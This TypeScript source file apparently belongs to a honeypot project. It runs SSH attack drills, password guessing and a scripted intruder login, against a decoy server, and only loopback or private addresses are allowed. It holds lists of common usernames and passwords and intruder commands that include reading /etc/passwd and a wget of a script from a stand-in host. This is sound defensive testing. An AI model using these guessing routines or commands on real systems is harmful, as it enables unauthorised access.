/**
 * SSH drills against the decoy SSH server (docs/12-phase-ssh-watch.md), never against anything
 * else: the target must be a loopback or private address. `ssh-guessing` tries wrong passwords over
 * a few connections; `ssh-intruder` logs in with a weak pair and types a few commands. Each drill
 * writes `started` and `ended` lines to the truth file, like the web waves.
 */
import { isIP } from "node:net";
import {
  AddressRanges,
  EXPECTED_VERDICT,
  type SshDrillPattern,
  type WaveEndedLine,
  type WaveStartedLine,
} from "@night-watch/shared";
import ssh2, { type Client, type ConnectConfig } from "ssh2";
import type { Rng } from "./rng.js";

/** The only addresses a drill may connect to: loopback and the private ranges. */
export const DRILL_TARGETS = AddressRanges.parse(
  "127.0.0.0/8,10.0.0.0/8,172.16.0.0/12,192.168.0.0/16,::1/128,fc00::/7",
);
export const DEFAULT_SSH_TARGET = "127.0.0.1:2222";

export interface SshTarget {
  readonly host: string;
  readonly port: number;
}

/** Parses `host:port` (`[v6]:port` for IPv6); only loopback or private IP addresses. */
export function parseSshTarget(text: string): SshTarget | { readonly error: string } {
  const at = text.lastIndexOf(":");
  const rawHost = at > 0 ? text.slice(0, at) : "";
  const host = rawHost.startsWith("[") && rawHost.endsWith("]") ? rawHost.slice(1, -1) : rawHost;
  const port = Number(text.slice(at + 1));
  if (isIP(host) === 0 || !Number.isInteger(port) || port < 1 || port > 65_535)
    return { error: `--ssh-target must be ip:port, got "${text}"` };
  if (!DRILL_TARGETS.has(host))
    return {
      error: `refusing SSH target ${host}: drills only go to loopback or private addresses`,
    };
  return { host, port };
}

/** Usernames and passwords bots try; none of them is one of the decoy's weak pairs. */
export const GUESS_USERNAMES = [
  "root",
  "admin",
  "oracle",
  "pi",
  "postgres",
  "user",
  "git",
] as const;
export const GUESS_PASSWORDS = [
  "password",
  "admin123",
  "qwerty",
  "letmein",
  "P@ssw0rd",
  "changeit",
  "raspberry",
  "toor",
] as const;
/** The weak pair the intruder drill logs in with (one of the decoy's defaults). */
export const INTRUDER_LOGIN = { username: "root", password: "123456" } as const;
export const INTRUDER_COMMANDS = [
  "uname -a",
  "whoami",
  "cat /etc/passwd",
  "wget http://203.0.113.50/x.sh",
  "history",
] as const;

export interface DrillOptions {
  readonly target: SshTarget;
  readonly intensity: number;
  readonly rng: Rng;
  readonly runId: string;
  readonly waveId: string;
  /** Pause between typed commands (tests shorten it). */
  readonly typeDelayMs?: number;
  readonly timeoutMs?: number;
}

export interface DrillResult {
  readonly truth: WaveEndedLine;
  /** Login attempts that got an answer, and connections that failed. */
  readonly attempts: number;
  readonly failed: number;
  readonly loggedIn: boolean;
}

function connection(target: SshTarget, extra: Partial<ConnectConfig>, timeoutMs: number) {
  const client: Client = new ssh2.Client();
  return {
    client,
    ready: new Promise<boolean>((resolve) => {
      client.on("ready", () => {
        resolve(true);
      });
      client.on("error", () => {
        resolve(false);
      });
      client.on("close", () => {
        resolve(false);
      });
      client.connect({
        host: target.host,
        port: target.port,
        readyTimeout: timeoutMs,
        ...extra,
      });
    }),
  };
}

/** One connection trying `passwords` for `username`; resolves with how many were tried. */
async function guess(
  target: SshTarget,
  username: string,
  passwords: readonly string[],
  timeoutMs: number,
): Promise<number> {
  let tried = 0;
  const { client, ready } = connection(
    target,
    {
      username,
      authHandler: (_methods, _partial, next) => {
        const password = passwords[tried];
        if (password === undefined) {
          // `false` tells ssh2 to stop trying; its types only list methods.
          (next as unknown as (stop: false) => void)(false);
          return;
        }
        tried += 1;
        next({ type: "password", username, password });
      },
    },
    timeoutMs,
  );
  await ready;
  client.end();
  return tried;
}

/** `ssh-guessing`: intensity x 4 connections, 4 wrong passwords each. */
async function runGuessing(options: DrillOptions): Promise<{ attempts: number; failed: number }> {
  let attempts = 0;
  let failed = 0;
  for (let i = 0; i < options.intensity * 4; i += 1) {
    const passwords = [0, 1, 2, 3].map(() => options.rng.pick(GUESS_PASSWORDS));
    const tried = await guess(
      options.target,
      options.rng.pick(GUESS_USERNAMES),
      passwords,
      options.timeoutMs ?? 10_000,
    );
    attempts += tried;
    if (tried === 0) failed += 1;
  }
  return { attempts, failed };
}

/** Types each command into an interactive shell, then logs out. */
function typeCommands(client: Client, commands: readonly string[], delayMs: number): Promise<void> {
  return new Promise((resolve) => {
    client.shell({ term: "xterm" }, (error, stream) => {
      if (error !== undefined) {
        resolve();
        return;
      }
      stream.on("data", () => undefined);
      stream.on("close", () => {
        resolve();
      });
      void (async () => {
        for (const command of [...commands, "exit"]) {
          await new Promise((wait) => setTimeout(wait, delayMs));
          stream.write(`${command}\r`);
        }
      })();
    });
  });
}

/** `ssh-intruder`: two wrong passwords, then the weak pair, then a few commands. */
async function runIntruder(
  options: DrillOptions,
): Promise<{ attempts: number; failed: number; loggedIn: boolean }> {
  const timeoutMs = options.timeoutMs ?? 10_000;
  const wrong = await guess(options.target, INTRUDER_LOGIN.username, ["admin", "toor"], timeoutMs);
  const { client, ready } = connection(
    options.target,
    { username: INTRUDER_LOGIN.username, password: INTRUDER_LOGIN.password },
    timeoutMs,
  );
  const loggedIn = await ready;
  if (loggedIn) await typeCommands(client, INTRUDER_COMMANDS, options.typeDelayMs ?? 400);
  client.end();
  return { attempts: wrong + 1, failed: loggedIn ? 0 : 1, loggedIn };
}

/** The drill's `started` truth line. The address is the target's when it is loopback. */
export function drillStartedLine(
  pattern: SshDrillPattern,
  options: Pick<DrillOptions, "runId" | "waveId" | "target">,
  startedAt: Date,
): WaveStartedLine {
  return {
    event: "started",
    run_id: options.runId,
    wave_id: options.waveId,
    pattern,
    started_at: startedAt.toISOString(),
    address: options.target.host.startsWith("127.") ? options.target.host : "mixed",
    expected_verdict: EXPECTED_VERDICT[pattern],
  };
}

/** Runs one drill; `onStarted` gets the started line before the first connection. */
export async function runSshDrill(
  pattern: SshDrillPattern,
  options: DrillOptions,
  onStarted?: (line: WaveStartedLine) => void,
): Promise<DrillResult> {
  const started = drillStartedLine(pattern, options, new Date());
  onStarted?.(started);
  const result =
    pattern === "ssh-guessing"
      ? { ...(await runGuessing(options)), loggedIn: false }
      : await runIntruder(options);
  return {
    truth: {
      ...started,
      event: "ended",
      ended_at: new Date().toISOString(),
      visitor_ids: [],
      sent: result.attempts,
      failed: result.failed,
    },
    ...result,
  };
}
